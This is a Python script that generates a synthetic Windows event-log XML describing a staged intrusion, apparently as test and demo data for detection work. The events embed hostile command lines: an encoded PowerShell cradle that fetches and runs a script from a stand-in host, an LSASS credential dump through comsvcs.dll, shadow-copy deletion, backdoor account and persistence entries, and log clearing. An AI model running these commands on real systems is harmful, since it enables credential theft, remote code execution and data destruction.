#!/usr/bin/env python3
"""Write a synthetic event log export that tells one intrusion story, for the demo and the tests."""
import base64
import sys
from datetime import datetime, timedelta, timezone
from xml.sax.saxutils import escape, quoteattr

START = datetime(2026, 3, 10, 22, 0, tzinfo=timezone.utc)
HOST = "FIN-PC07.corp.example"
ATTACKER = "203.0.113.66"


def event(seconds, event_id, channel="Security", provider="Microsoft-Windows-Security-Auditing", **data):
    when = (START + timedelta(seconds=seconds)).strftime("%Y-%m-%dT%H:%M:%S.1234567Z")
    fields = "".join(f"<Data Name={quoteattr(k.replace('__', ' '))}>{escape(str(v))}</Data>" for k, v in data.items())
    return (f"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='{provider}'/>"
            f"<EventID>{event_id}</EventID><TimeCreated SystemTime='{when}'/><Channel>{channel}</Channel>"
            f"<Computer>{HOST}</Computer></System><EventData>{fields}</EventData></Event>")


def story():
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://files.example.test/a.ps1')"
    encoded = base64.b64encode(payload.encode("utf-16-le")).decode()
    out = [
        # Everyday noise
        event(-600, 4624, TargetUserName="sara", TargetDomainName="CORP", IpAddress="10.0.0.21", LogonType=3),
        event(-500, 4625, TargetUserName="sara", TargetDomainName="CORP", IpAddress="10.0.0.21", LogonType=3),
        event(-400, 4688, SubjectUserName="sara", CommandLine=r"C:\Windows\System32\notepad.exe report.txt"),
        event(-300, 7045, "System", "Service Control Manager", ServiceName="Printer Helper", ImagePath=r"C:\Program Files\Printer\helper.exe"),
    ]
    # Brute force, then a hit
    out += [event(i * 5, 4625, TargetUserName="administrator", TargetDomainName="CORP", IpAddress=ATTACKER, LogonType=10) for i in range(25)]
    out += [
        event(140, 4624, TargetUserName="administrator", TargetDomainName="CORP", IpAddress=ATTACKER, LogonType=10),
        event(200, 4688, SubjectUserName="administrator", CommandLine=f"powershell.exe -nop -w hidden -enc {encoded}"),
        event(260, 4720, SubjectUserName="administrator", TargetUserName="support_01", TargetDomainName="FIN-PC07"),
        event(265, 4732, SubjectUserName="administrator", MemberName="-", MemberSid="S-1-5-21-1-2-3-1009",
              TargetUserName="Administrators", TargetDomainName="Builtin", TargetSid="S-1-5-32-544"),
        event(300, 7045, "System", "Service Control Manager", ServiceName="WinUpdateSvc", ImagePath=r"%COMSPEC% /c C:\Users\Public\svch0st.exe"),
        event(330, 4698, SubjectUserName="administrator", TaskName=r"\Updater",
              TaskContent=r"<Task><Actions><Exec><Command>powershell.exe</Command><Arguments>-File C:\Users\Public\u.ps1</Arguments></Exec></Actions></Task>"),
        event(400, 4688, SubjectUserName="administrator", CommandLine=r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniD" + r"ump 640 C:\Users\Public\l.dmp full"),
        event(500, 4688, SubjectUserName="administrator", CommandLine="vssadmin.exe delete shadows /all /quiet"),
        f"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Eventlog'/>"
        f"<EventID>1102</EventID><TimeCreated SystemTime='2026-03-10T22:10:00.0000000Z'/><Channel>Security</Channel><Computer>{HOST}</Computer></System>"
        "<UserData><LogFileCleared xmlns='http://manifests.microsoft.com/win/2004/08/windows/eventlog'><SubjectUserName>administrator</SubjectUserName>"
        "</LogFileCleared></UserData></Event>",
    ]
    return out


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "sample.xml"
    with open(target, "w", encoding="utf-8") as f:
        f.write("<Events>\n" + "\n".join(story()) + "\n</Events>\n")
    print("wrote", target)
